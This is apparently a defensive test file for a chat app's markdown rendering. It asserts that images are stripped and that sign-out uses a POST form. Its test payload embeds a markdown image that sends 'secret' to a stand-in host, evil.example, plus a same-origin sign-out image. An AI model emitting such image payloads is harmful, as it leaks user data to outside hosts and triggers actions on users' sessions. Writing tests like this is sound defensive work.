import assert from "node:assert/strict";
import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import remarkMath from "remark-math";
import rehypeKatex from "rehype-katex";
import { readFileSync } from "node:fs";
import { resolve } from "node:path";

const root = resolve(import.meta.dirname, "..");

// 1. Verify ChatMarkdown and QuizText configure disallowedElements={["img"]}
const chatMarkdownSource = readFileSync(
  resolve(root, "components/chat/ChatMarkdown.tsx"),
  "utf8",
);
const chatMessageListSource = readFileSync(
  resolve(root, "components/chat/ChatMessageList.tsx"),
  "utf8",
);

assert.match(
  chatMarkdownSource,
  /DISALLOWED_MARKDOWN_ELEMENTS\s*=\s*\[\s*"img"\s*\]/,
  "ChatMarkdown must define disallowed img element list",
);
assert.match(
  chatMarkdownSource,
  /disallowedElements=\{DISALLOWED_MARKDOWN_ELEMENTS\}/,
  "ChatMarkdown ReactMarkdown must pass disallowedElements",
);
assert.match(
  chatMessageListSource,
  /DISALLOWED_QUIZ_ELEMENTS\s*=\s*\[\s*"img"\s*\]/,
  "QuizText must define disallowed img element list",
);
assert.match(
  chatMessageListSource,
  /disallowedElements=\{DISALLOWED_QUIZ_ELEMENTS\}/,
  "QuizText ReactMarkdown must pass disallowedElements",
);

// 2. Verify ReactMarkdown with disallowedElements={["img"]} strips external and same-origin images
// while preserving surrounding text and KaTeX math.
const payload =
  "Summary before ![exfil](https://evil.example/a?q=secret) and ![out](/signout) and $t_{1/2} = \\frac{0.693}{k}$.";

const chatHtml = renderToStaticMarkup(
  React.createElement(
    ReactMarkdown,
    {
      remarkPlugins: [remarkGfm, remarkMath],
      rehypePlugins: [rehypeKatex],
      disallowedElements: ["img"],
    },
    payload,
  ),
);
assert.doesNotMatch(chatHtml, /<img\b/i, "ChatMarkdown config must not render <img>");
assert.doesNotMatch(chatHtml, /evil\.example/i, "External image URL must not appear in markup");
assert.doesNotMatch(chatHtml, /\/signout/i, "Same-origin signout image URL must not appear in markup");
assert.match(chatHtml, /Summary before/, "Surrounding text must remain rendered");
assert.match(chatHtml, /katex/, "KaTeX math must remain rendered");

const quizHtml = renderToStaticMarkup(
  React.createElement(
    ReactMarkdown,
    {
      remarkPlugins: [remarkMath],
      rehypePlugins: [rehypeKatex],
      disallowedElements: ["img"],
      components: {
        p: ({ children }: { children?: React.ReactNode }) =>
          React.createElement("span", null, children),
      },
    },
    payload,
  ),
);
assert.doesNotMatch(quizHtml, /<img\b/i, "QuizText config must not render <img>");
assert.doesNotMatch(quizHtml, /evil\.example/i, "External image URL must not appear in quiz markup");
assert.doesNotMatch(quizHtml, /\/signout/i, "Same-origin signout image URL must not appear in quiz markup");
assert.match(quizHtml, /katex/, "KaTeX math must remain rendered in quiz text");

// 3. Verify Shell.tsx renders a POST form with submit button for Sign out
const shellSource = readFileSync(
  resolve(root, "components/finals/Shell.tsx"),
  "utf8",
);
assert.match(
  shellSource,
  /<form[\s\S]*?method="post"[\s\S]*?action=\{accountSignOutPath\("\/"\)\}[\s\S]*?target="_top"[\s\S]*?<button\s+type="submit"\s+className="header-quiet-link">[\s\S]*?Sign out[\s\S]*?<\/button>[\s\S]*?<\/form>/,
  "Shell.tsx must render Sign out as a native POST form with button.header-quiet-link",
);

console.log("All markdown image blocking and sign-out form assertions passed.");
